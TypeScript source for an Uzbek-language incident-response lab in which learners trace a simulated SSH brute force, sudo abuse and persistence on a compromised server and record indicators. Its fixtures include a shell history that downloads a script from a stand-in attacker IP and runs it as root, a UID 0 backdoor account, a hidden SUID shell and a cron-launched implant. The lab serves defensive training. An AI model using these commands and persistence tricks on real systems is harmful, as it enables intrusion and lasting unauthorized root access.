import { dir, file, fileWith } from '../../engine/terminal/fs';
import type { Lab } from '../types';
import { fileAt } from './helpers';
import { runs } from './linuxPlanA';

/*
 * The course plan's exploitation module (4) from the responder's side: a web server where someone guessed an SSH
 * password, abused a sudo rule, and left an account, a SUID copy of a shell, a cron job, an implant and an SSH key.
 * The learner finds each trace with ordinary commands and writes the indicators down. No exploitation is shown:
 * the logs and files are what such an intrusion leaves behind.
 */

const HOST = 'qaydnoma-web-02';
const BRUTE_IP = '203.0.113.88';
const NOISE_IP = '198.51.100.77';
const BREACHED = 'deploy';
const BACKDOOR_USER = 'sysupd';
const SUID_COPY = '/usr/local/bin/.bk';
const CRON_FILE = '/etc/cron.d/sys-update';
const IMPLANT = '/var/tmp/.x/kworkerd';
const IMPLANT_PORT = 31337;
const DROPPER = '/tmp/.u.py';
const ROGUE_KEY_COMMENT = 'x@kali';

const BRUTE_NAMES = ['root', 'admin', 'ubuntu', 'test', 'oracle', 'postgres', 'git', 'deploy', 'user', 'ftp', 'www', 'backup'];
const pad = (n: number) => String(n).padStart(2, '0');
const at = (min: number, sec: number) => `Nov 28 ${pad(3 + Math.floor(min / 60))}:${pad(min % 60)}:${pad(sec)}`;

function authLog(): { text: string; bruteFails: number } {
  const lines: string[] = [];
  let pid = 4100;
  lines.push(`Nov 28 01:02:11 ${HOST} sshd[3901]: Accepted publickey for aziz from 192.0.2.25 port 51022 ssh2: ED25519 SHA256:k3VqZmF0aGVyb2ZhbGxsaWVzYW5kcGFzc3dvcmRz`);
  lines.push(`Nov 28 01:02:11 ${HOST} sshd[3901]: pam_unix(sshd:session): session opened for user aziz(uid=1000) by (uid=0)`);
  for (let i = 0; i < 5; i++) lines.push(`Nov 28 02:${pad(14 + i)}:0${i} ${HOST} sshd[${3950 + i}]: Failed password for invalid user admin from ${NOISE_IP} port ${40100 + i} ssh2`);
  // 03:10–03:24: a password-guessing run against common names, ending in a hit on "deploy".
  let fails = 0;
  for (let round = 0; round < 5; round++) {
    for (let k = 0; k < BRUTE_NAMES.length; k++) {
      const name = BRUTE_NAMES[k]!;
      const min = 10 + Math.floor((round * BRUTE_NAMES.length + k) / 5);
      const sec = ((round * BRUTE_NAMES.length + k) * 11) % 60;
      const invalid = !['root', 'deploy', 'backup'].includes(name);
      lines.push(`${at(min, sec)} ${HOST} sshd[${pid++}]: Failed password for ${invalid ? 'invalid user ' : ''}${name} from ${BRUTE_IP} port ${50000 + fails} ssh2`);
      fails++;
    }
  }
  lines.push(`${at(25, 3)} ${HOST} sshd[${pid}]: Accepted password for ${BREACHED} from ${BRUTE_IP} port 50999 ssh2`);
  lines.push(`${at(25, 3)} ${HOST} sshd[${pid}]: pam_unix(sshd:session): session opened for user ${BREACHED}(uid=1001) by (uid=0)`);
  lines.push(`${at(31, 2)} ${HOST} sudo:   ${BREACHED} : TTY=pts/0 ; PWD=/home/${BREACHED} ; USER=root ; COMMAND=/usr/bin/python3 ${DROPPER}`);
  lines.push(`${at(31, 2)} ${HOST} sudo: pam_unix(sudo:session): session opened for user root(uid=0) by ${BREACHED}(uid=1001)`);
  lines.push(`${at(33, 40)} ${HOST} useradd[4402]: new user: name=${BACKDOOR_USER}, UID=0, GID=0, home=/home/${BACKDOOR_USER}, shell=/bin/bash, from=/dev/pts/0`);
  lines.push(`${at(34, 12)} ${HOST} passwd[4410]: pam_unix(passwd:chauthtok): password changed for ${BACKDOOR_USER}`);
  lines.push(`Nov 28 08:15:40 ${HOST} sshd[5120]: Accepted publickey for aziz from 192.0.2.25 port 52211 ssh2: ED25519 SHA256:k3VqZmF0aGVyb2ZhbGxsaWVzYW5kcGFzc3dvcmRz`);
  return { text: lines.join('\n') + '\n', bruteFails: fails };
}

const AUTH = authLog();
const ELF = (name: string) => `\x7fELF\x02\x01\x01\x00${'\x00'.repeat(8)}${name} build 2026 .text .data`;

const PASSWD = [
  'root:x:0:0:root:/root:/bin/bash',
  'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin',
  'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin',
  'sshd:x:110:65534::/run/sshd:/usr/sbin/nologin',
  'aziz:x:1000:1000:Aziz Karimov:/home/aziz:/bin/bash',
  `${BREACHED}:x:1001:1001:CI deploy:/home/${BREACHED}:/bin/bash`,
  `${BACKDOOR_USER}:x:0:0::/home/${BACKDOOR_USER}:/bin/bash`,
].join('\n') + '\n';

const AUTHORIZED_KEYS = [
  'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJq7bW9ua2V5Zm9yYXppemthcmltb3ZvbmFsYXB0b3A aziz@noutbuk',
  `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHg ${ROGUE_KEY_COMMENT}`,
].join('\n') + '\n';

const IOC_FILE = '/root/ioc.txt';

export const dtLinux: Lab = {
  id: 'dt03-linux-iz',
  title: 'Buzilgan Linux server: parol hujumidan persistence\'gacha izlar',
  summary: "4-modul himoyachi tomonidan: auth.log'da SSH parol hujumi va muvaffaqiyatli kirish, xavfli sudo qoidasi, UID 0 bo'lgan yangi hisob, SUID nusxa, cron orqali persistence, /var/tmp'dan ishlayotgan implant va uning porti, begona SSH kaliti — oddiy buyruqlar bilan topib, IOC ro'yxatini yozish.",
  minutes: 60,
  level: 2,
  intro:
    `\`${HOST}\` — Qaydnoma'ning ikkinchi veb-serveri. Monitoring tunda 31337-portda noma'lum xizmat paydo bo'lganini ko'rsatdi. Siz insidentga javob beruvchisiz va serverga root sifatida kirdingiz.\n\n` +
    "Maqsad — hujumchi **nima qilganini** izlardan tiklash va har bir izni (IOC) yozib olish:\n\n" +
    "```\nkirish (parol tanlash) → huquq oshirish (sudo) → orqa eshiklar (hisob, SUID, cron, SSH kalit) → implant\n```\n\n" +
    "Hech narsani o'chirmang — avval dalillarni yig'ing (b3 bosqichidagi qoida: tahlil, keyin tozalash). Hujum usullarining o'zi qonuniy platformalarda (TryHackMe, Hack The Box) mashq qilinadi.",
  shell: () => ({
    host: HOST,
    user: 'root',
    cwd: '/root',
    fs: {
      root: dir({ '.ssh': dir({ authorized_keys: file(AUTHORIZED_KEYS, 0o600, 'root') }, 0o700, 'root'), '.bash_history': file('ls -la\nsystemctl status nginx\n', 0o600, 'root') }, 0o700, 'root'),
      home: {
        aziz: dir({}, 0o750, 'aziz'),
        [BREACHED]: dir({ '.bash_history': file(`id\nsudo -l\ncurl -s -o ${DROPPER} http://203.0.113.88/u.py\nsudo /usr/bin/python3 ${DROPPER}\nexit\n`, 0o600, BREACHED) }, 0o750, BREACHED),
        [BACKDOOR_USER]: dir({}, 0o700, 'root'),
      },
      etc: {
        passwd: file(PASSWD, 0o644, 'root'),
        'sudoers.d': dir({ [BREACHED]: file(`# CI uchun vaqtinchalik (2025-03)\n${BREACHED} ALL=(ALL) NOPASSWD: /usr/bin/python3\n`, 0o440, 'root') }, 0o750, 'root'),
        'cron.d': dir({
          'e2scrub_all': file('30 3 * * 0 root test -e /run/systemd/system || SERVICE_MODE=1 /usr/lib/x86_64-linux-gnu/e2fsprogs/e2scrub_all_cron\n', 0o644, 'root'),
          'sys-update': file(`*/5 * * * * root pgrep -f kworkerd >/dev/null || ${IMPLANT} -p ${IMPLANT_PORT} >/dev/null 2>&1\n`, 0o644, 'root'),
        }),
      },
      usr: {
        bin: {
          passwd: fileWith(ELF('passwd'), { mode: 0o4755, owner: 'root' }),
          sudo: fileWith(ELF('sudo'), { mode: 0o4755, owner: 'root' }),
          su: fileWith(ELF('su'), { mode: 0o4755, owner: 'root' }),
          python3: fileWith(ELF('python3'), { mode: 0o755, owner: 'root' }),
          bash: fileWith(ELF('bash'), { mode: 0o755, owner: 'root' }),
        },
        local: { bin: { '.bk': fileWith(ELF('bash'), { mode: 0o4755, owner: 'root' }) } },
      },
      var: {
        log: { 'auth.log': file(AUTH.text, 0o640, 'root') },
        tmp: dir({ '.x': dir({ kworkerd: fileWith(ELF('kworkerd'), { mode: 0o755, owner: 'root' }) }) }, 0o1777, 'root'),
      },
      tmp: dir({ '.u.py': file('# (fayl hujumchi tomonidan o\'chirilgan; faqat nomi qolgan)\n', 0o644, BREACHED) }, 0o1777, 'root'),
    },
    system: {
      procs: [
        { pid: 1, ppid: 0, user: 'root', cmd: '/sbin/init', cpu: 0.0, mem: 0.3, start: 'Nov27' },
        { pid: 611, ppid: 1, user: 'root', cmd: '/usr/sbin/sshd -D', cpu: 0.0, mem: 0.2, start: 'Nov27' },
        { pid: 640, ppid: 1, user: 'root', cmd: '/usr/sbin/cron -f', cpu: 0.0, mem: 0.1, start: 'Nov27' },
        { pid: 820, ppid: 1, user: 'root', cmd: 'nginx: master process /usr/sbin/nginx', cpu: 0.0, mem: 0.4, start: 'Nov27' },
        { pid: 821, ppid: 820, user: 'www-data', cmd: 'nginx: worker process', cpu: 0.2, mem: 0.6, start: 'Nov27' },
        { pid: 4630, ppid: 1, user: 'root', cmd: `${IMPLANT} -p ${IMPLANT_PORT}`, cpu: 0.4, mem: 0.3, start: '03:40' },
        { pid: 5200, ppid: 611, user: 'root', cmd: '-bash', cpu: 0.0, mem: 0.1, start: '08:20' },
      ],
      sockets: [
        { proto: 'tcp', local: '0.0.0.0:22', pid: 611 },
        { proto: 'tcp', local: '0.0.0.0:80', pid: 820 },
        { proto: 'tcp', local: `0.0.0.0:${IMPLANT_PORT}`, pid: 4630 },
      ],
    },
  }),
  tasks: [
    {
      id: 'brute',
      teach: ['grep', 'grep -o', 'grep -E', 'uniq -c'],
      text: "auth.log'dagi muvaffaqiyatsiz SSH urinishlarini (`Failed password`) manba IP bo'yicha sanang va ko'pidan kamiga tartiblang.",
      hint: '`grep "Failed password" /var/log/auth.log | grep -oE "from [0-9.]+" | sort | uniq -c | sort -rn`',
      solution: ['grep "Failed password" /var/log/auth.log | grep -oE "from [0-9.]+" | sort | uniq -c | sort -rn'],
      check: ({ line, output }) => line.includes('auth.log') && new RegExp(`^\\s*${AUTH.bruteFails}\\s+(from )?${BRUTE_IP.replace(/\./g, '\\.')}`).test(output.split('\n').find(Boolean) ?? ''),
    },
    {
      id: 'accepted',
      text: `Parol tanlash muvaffaqiyatli bo'lganmi? \`${BRUTE_IP}\` dan qabul qilingan (\`Accepted\`) kirishni toping — qaysi hisob?`,
      hint: `\`grep Accepted /var/log/auth.log | grep ${BRUTE_IP}\` — "Accepted password" (kalit emas, parol) va oldin 60 ta xato: parol taxmin qilingan.`,
      solution: [`grep Accepted /var/log/auth.log | grep ${BRUTE_IP}`],
      check: ({ output }) => output.includes(`Accepted password for ${BREACHED} from ${BRUTE_IP}`),
    },
    {
      id: 'history',
      text: `\`${BREACHED}\` kirgach nima qildi? Uning buyruqlar tarixini o'qing.`,
      hint: `\`cat /home/${BREACHED}/.bash_history\` — \`sudo -l\` (qaysi sudo huquqlari bor?), keyin fayl yuklab olish va uni sudo bilan ishga tushirish.`,
      solution: [`cat /home/${BREACHED}/.bash_history`],
      check: ({ line, output }) => runs(line, 'cat') && line.includes('.bash_history') && output.includes(DROPPER),
    },
    {
      id: 'sudo-log',
      text: "auth.log'da sudo orqali root nomidan bajarilgan buyruqlarni (`COMMAND=`) toping.",
      hint: '`grep "COMMAND=" /var/log/auth.log`',
      solution: ['grep "COMMAND=" /var/log/auth.log'],
      check: ({ output }) => output.includes(`COMMAND=/usr/bin/python3 ${DROPPER}`),
    },
    {
      id: 'sudoers',
      text: `Nega bu ishladi? \`${BREACHED}\` ning sudo qoidasini \`/etc/sudoers.d/\` dan o'qing. Interpretatorga (python3) parolsiz root huquqi berish nimani anglatadi?`,
      hint: `\`cat /etc/sudoers.d/${BREACHED}\` — python3 istalgan kodni bajaradi, demak bu qoida amalda "to'liq root" degani. Tuzatish: qoidani olib tashlash yoki aniq skriptga cheklash.`,
      solution: [`cat /etc/sudoers.d/${BREACHED}`],
      check: ({ line, output }) => line.includes('sudoers.d') && output.includes('NOPASSWD: /usr/bin/python3'),
    },
    {
      id: 'uid0',
      teach: ['awk', 'awk -F'],
      text: "Root huquqli hisoblar: `/etc/passwd` da UID (3-maydon) 0 bo'lgan hisoblarni chiqaring. Root'dan boshqasi bormi?",
      hint: "`awk -F: '$3 == 0 {print $1}' /etc/passwd` — auth.log'da uning yaratilishi ham bor: `grep useradd /var/log/auth.log`.",
      solution: ["awk -F: '$3 == 0 {print $1}' /etc/passwd"],
      // Just the names (awk '{print $1}') or the whole lines (grep ':0:0:') — either shows the account.
      check: ({ line, output }) => line.includes('/etc/passwd') && output.split('\n').some((s) => s.trim() === BACKDOOR_USER || s.startsWith(`${BACKDOOR_USER}:x:0:`)),
    },
    {
      id: 'suid',
      teach: ['find', 'find -perm'],
      text: "SUID bitli fayllarni butun tizimdan qidiring. Qaysi biri o'z joyida emas?",
      hint: "`find / -perm -4000 -type f 2>/dev/null` — passwd, sudo, su — odatiy. Yashirin nomli (nuqta bilan) va /usr/local/bin'dagi SUID nusxa — root qobig'iga qaytish yo'li.",
      solution: ['find / -perm -4000 -type f 2>/dev/null'],
      check: ({ line, output }) => runs(line, 'find') && output.includes(SUID_COPY),
    },
    {
      id: 'cron',
      text: "Persistence: `/etc/cron.d/` dagi fayllarni ko'rib chiqing. Qaysi biri begona va u nimani ishga tushiradi?",
      hint: '`ls -la /etc/cron.d/` keyin `cat /etc/cron.d/sys-update` — har 5 daqiqada implant o\'chib qolgan bo\'lsa qayta ishga tushiriladi.',
      solution: ['ls -la /etc/cron.d/', `cat ${CRON_FILE}`],
      check: ({ line, output }) => line.includes('cron.d') && output.includes(IMPLANT),
    },
    {
      id: 'process',
      teach: ['ps', 'ps aux'],
      text: "Implant hozir ishlayaptimi? Jarayonlar ro'yxatidan uni toping.",
      hint: '`ps aux | grep kworkerd` — haqiqiy kworker yadro oqimlari [kvadrat qavsda] bo\'ladi va /var/tmp\'dan ishga tushmaydi.',
      solution: ['ps aux | grep kworkerd'],
      check: ({ line, output }) => runs(line, 'ps') && output.includes(`${IMPLANT} -p ${IMPLANT_PORT}`),
    },
    {
      id: 'socket',
      teach: ['ss', 'ss -l', 'ss -p'],
      text: "Implant qaysi portni tinglayapti? Tinglayotgan TCP portlarni jarayon nomi bilan chiqaring.",
      hint: '`ss -tlnp`',
      solution: ['ss -tlnp'],
      check: ({ line, output }) => (runs(line, 'ss') || runs(line, 'netstat')) && output.includes(`:${IMPLANT_PORT}`),
    },
    {
      id: 'ssh-key',
      text: "Yana bir orqa eshik: root'ning `authorized_keys` faylida begona kalit bormi? Kalit izohini (oxirgi so'z) toping.",
      hint: '`cat /root/.ssh/authorized_keys` — aziz@noutbuk tanish, ikkinchisi emas.',
      solution: ['cat /root/.ssh/authorized_keys'],
      check: ({ line, output }) => line.includes('authorized_keys') && output.includes(ROGUE_KEY_COMMENT),
    },
    {
      id: 'hash',
      teach: ['sha256sum'],
      text: "Implant faylining SHA-256 xeshini hisoblang — bu IOC boshqa serverlarda qidirish va tahdid razvedkasiga yuborish uchun kerak.",
      hint: `\`sha256sum ${IMPLANT}\``,
      solution: [`sha256sum ${IMPLANT}`],
      check: ({ output }) => new RegExp(`^[0-9a-f]{64}\\s+${IMPLANT.replace(/\./g, '\\.')}$`).test(output.trim()),
    },
    {
      id: 'challenge-ioc',
      challenge: true,
      text: `Hisobot uchun \`${IOC_FILE}\` faylini yarating: unda hujumchi IP'si, yaratilgan hisob nomi, persistence cron fayli yo'li va implant porti bo'lsin (har biri alohida qatorda).`,
      hint: 'Topganlaringizni echo va >> bilan faylga yozing.',
      solution: [`echo ${BRUTE_IP} > ${IOC_FILE}`, `echo ${BACKDOOR_USER} >> ${IOC_FILE}`, `echo ${CRON_FILE} >> ${IOC_FILE}`, `echo ${IMPLANT_PORT} >> ${IOC_FILE}`],
      check: ({ state }) => {
        const t = fileAt(state, IOC_FILE) ?? '';
        const ls = t.split('\n').map((s) => s.trim());
        return ls.includes(BRUTE_IP) && ls.includes(BACKDOOR_USER) && ls.includes(CRON_FILE) && ls.includes(String(IMPLANT_PORT));
      },
    },
  ],
};
